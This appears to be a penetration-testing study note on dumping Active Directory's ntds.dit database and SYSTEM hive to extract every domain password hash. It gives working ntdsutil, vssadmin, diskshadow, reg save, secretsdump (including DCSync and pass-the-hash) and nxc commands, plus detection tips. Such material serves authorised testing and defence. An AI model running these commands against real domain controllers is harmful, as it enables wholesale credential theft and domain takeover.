---
title: Obtaining access to back-up NTDS.dit file
description: Explain how to obtain a usable copy of ntds.dit from backups, VSS snapshots, or IFM and validate the extracted hashes.
topic: Domain Dominance
tags:
  - pentest
  - active-directory
  - domain-dominance
  - credential-access
  - ntds-dit
  - oscp
  - sec560
---

# Obtaining access to back-up NTDS.dit file

> [!note] Phase
> **Domain Dominance** — attacking the Active Directory infrastructure to get the "keys to the kingdom." With domain admin rights an attacker gets unlimited access to domain resources and can set up persistent, unconditional access to AD even after credentials change.

## Why the database matters

`ntds.dit` is the database for **Active Directory Domain Services (AD DS)**. It stores directory objects (users, computers, groups) and, on a writable DC, **protected credential data including password hashes**. Get a copy, extract the hashes, and use them for **cracking** or **[[OSCP/Reference/Active-Directory#Pass the hash|pass-the-hash]]**.

> [!warning] Exposure can outlast a password change
> A backup preserves the directory as it existed at a point in time. Changing a password does **not** rewrite older backups. The risk depends on which secrets were present, which remain valid, and who could read the copy — including the `krbtgt` key (see [[OSCP/06-Active-Directory/08-Golden-Ticket|Golden Ticket]]).

## Properties of `ntds.dit`

- Only accessible with **elevated privileges**.
- **Locked by the OS** while the DC is running (a normal file copy fails).
- **Encrypted** with the system key (the "boot key"), stored in the **SYSTEM registry hive** — so you need *both* the database and the SYSTEM hive to decrypt hashes.

## System state vs. VSS vs. IFM

Three terms get conflated — know the distinction:

| Term | What it is | Offensive relevance |
| --- | --- | --- |
| **System State backup** | Supported way to preserve AD DS for recovery. | A System State backup on a reachable repository/share can contain `ntds.dit`. |
| **Volume Shadow Copy Service (VSS)** | Snapshots a volume so locked files can be copied consistently. | Primary way to grab a locked `ntds.dit` live off a DC. |
| **Install from Media (IFM)** | Supplies initial directory data when promoting a new DC. | `ntdsutil` IFM conveniently dumps `ntds.dit` **and** the registry hives in one shot. |

## Ways to access the file

- **`ntdsutil.exe` IFM** — produces a readable copy of `ntds.dit` + hives (Method 1).
- **VSS / `diskshadow`** — shadow-copy the volume and copy the locked file out (Method 2).
- **Poorly secured backups** — DC backups left on open shares or centralized backup servers (Method 3). You don't always need the DC itself.

---

## Method 1 — `ntdsutil` IFM

The SYSTEM hive holds the key; IFM saves both `ntds.dit` and the registry hives together.

### Interactive session

```text
C:\> ntdsutil.exe
ntdsutil.exe: activate instance ntds
ntdsutil.exe: ifm
ifm: create full c:\temp
ifm: quit
ntdsutil.exe: quit
```

### One-liner version

```text
ntdsutil.exe 'ac i ntds' 'ifm' 'create full c:\temp' q q
```

> [!note]
> The output directory (`c:\temp`) can be changed to any location.

### Resulting file structure under `c:\temp`

```text
c:\temp\
├── Active Directory\
│   └── ntds.dit
└── registry\
    ├── SECURITY
    └── SYSTEM
```

---

## Method 2 — VSS / `diskshadow`

### Option A: `vssadmin` (Windows Server)

Create a shadow copy of the system volume, then copy the locked files out of it:

```text
C:\> vssadmin create shadow /for=C:
```

Note the returned **Shadow Copy Volume Name**, e.g. `\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1`, then copy from it:

```text
C:\> copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\ntds.dit C:\temp\ntds.dit
C:\> copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\temp\SYSTEM
```

### Option B: `diskshadow` script (scriptable, less noisy)

Save as `script.txt`:

```sql
set context persistent nowriters
add volume c: alias cdrive
create
expose %cdrive% z:
exec "cmd.exe" /c copy z:\windows\ntds\ntds.dit c:\temp\ntds.dit
delete shadows volume %cdrive%
reset
```

Run it:

```text
C:\> diskshadow /s script.txt
```

### Grab the hives directly

The SYSTEM/SECURITY hives aren't locked the way `ntds.dit` is — you can save them live:

```text
C:\> reg save HKLM\SYSTEM C:\temp\SYSTEM
C:\> reg save HKLM\SECURITY C:\temp\SECURITY
```

---

## Method 3 — find backups on shares

You often don't need to touch the DC. Enumerate reachable shares and backup repositories for `ntds.dit`, System State backups, or VM images / `.vhdx` of a DC. A general support or backup-operator group frequently has read access to DC backups even without DC admin rights — that's a full domain-hash compromise if you can read the files.

---

## Extracting the hashes — `secretsdump.py` (Impacket)

### From dumped files (offline / LOCAL)

Point it at the database and the SYSTEM hive:

```text
secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL
```

Add `-security SECURITY` to also pull LSA secrets / cached domain creds if you grabbed that hive.

### Remotely over the network (DCSync, needs DA or replication rights)

No file copy required — pull hashes straight off a live DC via replication:

```text
secretsdump.py -just-dc domain/user:password@dc_ip
```

Useful variants:

```text
secretsdump.py -just-dc-ntlm domain/user@dc_ip -hashes :<nthash>   # pass-the-hash, NTLM only
secretsdump.py -just-dc-user krbtgt domain/user@dc_ip              # target one account (krbtgt → Golden Ticket)
```

### NetExec / CrackMapExec equivalent

```bash
nxc smb dc_ip -u user -p password --ntds
```

> [!tip] What you actually need to decrypt
> `ntds.dit` **plus** the **SYSTEM** hive. Database alone is useless — the boot key in SYSTEM decrypts the hashes.

---

## Background: why IFM exists

"Install from Media" was built to stand up a new DC in a remote site without syncing the whole directory over a slow link — e.g., back up a New York DC, carry the media to LA, and let it replicate only subsequent changes. It mattered more with slow, metered links; rarely used by admins today, but it remains a handy offensive technique.

> [!warning] Detection (for awareness)
> `ntdsutil` IFM, shadow-copy creation, and `reg save` of SYSTEM/SECURITY on a DC are high-signal events. DCSync (`-just-dc`) generates **DRSUAPI replication** traffic — expected only between DCs, so replication requested by a workstation is a red flag. Keep extracted database files, hives, and hashes **out of your study vault**.

## See also

- [[OSCP/06-Active-Directory/12-DCSync|DCSync]] and [[OSCP/06-Active-Directory/13-DCShadow|DCShadow]] — compare live replication attacks with access to a stored backup.
- [[OSCP/06-Active-Directory/08-Golden-Ticket#Recovery|Golden Ticket recovery]] — why a leaked `krbtgt` key forces coordinated recovery.
- [[OSCP/06-Active-Directory/09-Silver-Ticket#Silver ticket use (reference)|Silver Ticket reference]] — how a service account's key affects the services that share it.
